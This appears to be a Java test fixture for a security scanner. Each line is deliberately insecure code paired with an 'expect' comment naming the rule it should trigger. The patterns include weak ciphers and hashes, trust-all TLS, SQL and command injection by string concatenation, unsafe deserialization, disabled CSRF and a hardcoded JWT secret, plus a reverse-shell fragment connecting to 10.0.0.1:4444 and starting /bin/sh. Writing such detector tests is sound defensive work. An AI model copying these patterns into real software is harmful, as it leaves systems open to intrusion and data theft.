import javax.crypto.*;
import java.security.*;

public class BadAudit {
    void crypto() throws Exception {
        // expect: java.crypto.weak-cipher
        Cipher c1 = Cipher.getInstance("DES/CBC/PKCS5Padding");
        // expect: java.crypto.weak-cipher
        Cipher c2 = Cipher.getInstance("AES");
        // expect: java.crypto.cbc-padding-oracle
        Cipher c3 = Cipher.getInstance("AES/CBC/PKCS5Padding");
        // expect: java.crypto.weak-hash
        MessageDigest md = MessageDigest.getInstance("MD5");
        KeyPairGenerator kpg = KeyPairGenerator.getInstance("RSA");
        // expect: java.crypto.weak-key-size
        kpg.initialize(1024);
        // expect: java.crypto.static-iv
        IvParameterSpec iv = new IvParameterSpec("0123456789abcdef".getBytes());
        // expect: java.crypto.weak-random
        String token = Long.toString(new Random().nextLong());
        for (byte b : digest) {
            // expect: java.crypto.bad-hex
            sb.append(Integer.toHexString(b & 0xff));
        }
    }

    // expect: java.crypto.custom-digest
    class MyDigest extends MessageDigest { }

    // expect: java.tls.trust-all
    class TrustAll implements X509TrustManager { }

    void net() throws Exception {
        // expect: java.tls.weak-protocol
        SSLContext ctx = SSLContext.getInstance("SSL");
        // expect: java.transport.cleartext-socket
        Socket s = new Socket("db.internal", 5432);
        // expect: java.xxe.parser
        DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
        // expect: java.deserialization
        ObjectInputStream ois = new ObjectInputStream(in);
        // expect: java.command.dynamic
        Runtime.getRuntime().exec("tar xf " + archive);
        // expect: java.sql.string-built
        stmt.executeQuery("SELECT * FROM t WHERE name = '" + name + "'");
        // expect: java.cookie.insecure
        cookie.setSecure(false);
        // expect: java.cors.permissive
        response.setHeader("Access-Control-Allow-Origin", "*");
        // expect: java.jwt.unverified
        DecodedJWT jwt = JWT.decode(token);
        // expect: java.jwt.hardcoded-secret
        Algorithm alg = Algorithm.HMAC256("secret");
        // expect: java.ldap.anonymous-or-poisoning
        env.put(Context.SECURITY_AUTHENTICATION, "none");
        // expect: java.file.permissive-permissions
        Files.setPosixFilePermissions(p, PosixFilePermissions.fromString("rwxrwxrwx"));
        // expect: java.reflection.dynamic
        Class<?> k = Class.forName(pluginName);
        // expect: java.url-rewriting
        String u = response.encodeURL("/cart");
    }

    protected void configure(HttpSecurity http) throws Exception {
        // expect: java.spring.csrf-disabled
        http.csrf().disable();
    }

    // expect: java.spring.request-mapping-any-method
    @RequestMapping("/transfer")
    public String transfer(Model m) { return "done"; }
}

// expect: java.rmi.object-parameter
interface Store extends Remote { void put(Object value) throws RemoteException; }

class Shell {
    void run() throws Exception {
        // expect: java.reverse-shell
        Socket s = new Socket("10.0.0.1", 4444); Process p = new ProcessBuilder("/bin/sh").redirectErrorStream(true).start();
    }
}

// expect: java.xss.blocklist-filter
class XSSRequestWrapper extends HttpServletRequestWrapper { }

class Trusting {
    // expect: java.tls.empty-cert-check
    public void checkServerTrusted(X509Certificate[] chain, String authType) throws CertificateException { }
}
